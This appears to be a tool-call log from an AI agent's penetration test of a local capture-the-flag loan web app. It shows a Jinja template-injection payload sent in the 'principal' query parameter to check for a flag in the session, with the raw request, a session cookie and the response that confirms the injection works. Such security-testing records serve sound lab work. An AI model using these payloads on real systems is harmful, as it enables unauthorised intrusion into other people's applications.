# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-8
- **Identifier**: session_flag_upper_oracle
- **Call ID**: 3JDO1TU1tzshsnrc13JiJCFmuGE

## Parameters

Parameter generation took **8.17s**

### Raw AI Response

``````````
```json
{
  "@action": "call-tool",
  "tool": "do_http_request",
  "identifier": "session_flag_upper_oracle",
  "params": {
    "url": "http://127.0.0.1:32848/total_loan_payments",
    "method": "GET",
    "query-params": "principal={%if 'FLAG' in (session ~ '')%}{%print(1)%}{%endif%}{%print(7*7)%}&payment=212.47&term=60",
    "headers": "Cookie: session=eyJ1c2VyX2lkIjoxfQ.aqS8ow.MFKenfJosUgCMZ62e8aVhlBEWAI",
    "https": "auto",
    "redirect-times": 0,
    "show-request": "no",
    "timeout": 10
  },
  "call_expectations": "~5s; 200 with '149' means 'FLAG' found in session string (critical finding); 200 with '49' means FLAG not in session; 500 means session access error"
}
```
``````````

### Parsed Parameters (YAML)

``````````yaml
headers: 'Cookie: session=eyJ1c2VyX2lkIjoxfQ.aqS8ow.MFKenfJosUgCMZ62e8aVhlBEWAI'
https: auto
method: GET
query-params: principal={%if 'FLAG' in (session ~ '')%}{%print(1)%}{%endif%}{%print(7*7)%}&payment=212.47&term=60
redirect-times: 0
show-request: "no"
timeout: 10
url: http://127.0.0.1:32848/total_loan_payments
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (GET http://127.0.0.1:32848/total_loan_payments)
[info] request packet (414 bytes):
GET /total_loan_payments?principal=%7B%25if+%27FLAG%27+in+%28session+~+%27%27%29%25%7D%7B%25print%281%29%25%7D%7B%25endif%25%7D%7B%25print%287%2A7%29%25%7D&payment=212.47&term=60 HTTP/1.1
Host: 127.0.0.1:32848
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Cookie: session=eyJ1c2VyX2lkIjoxfQ.aqS8ow.MFKenfJosUgCMZ62e8aVhlBEWAI


[info] remote 127.0.0.1:32848 is open
[info] dns: 102ns, connect: 281.362µs, server: 11.001582ms, total: 11.816611ms
[info] response: HTTP/1.1 200 OK (body size: 133)
[info] response packet [size:376] saved to /home/djx/yakit-projects/temp/http-response-1906512721.txt
[info] response packet (376 bytes):
HTTP/1.1 200 OK
Date: Fri, 04 Dec 2026 05:46:16 GMT
Server: Apache/2.4.67 (Debian)
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Vary: Cookie,Accept-Encoding
Content-Type: text/html; charset=utf-8
Content-Length: 133


        { "loan_principal": "49" ,"monthly_payment": "212.47", "loan_term_amount": "60", "total_loan_payments": "12748.2" }
        
``````````

## STDERR

(empty)
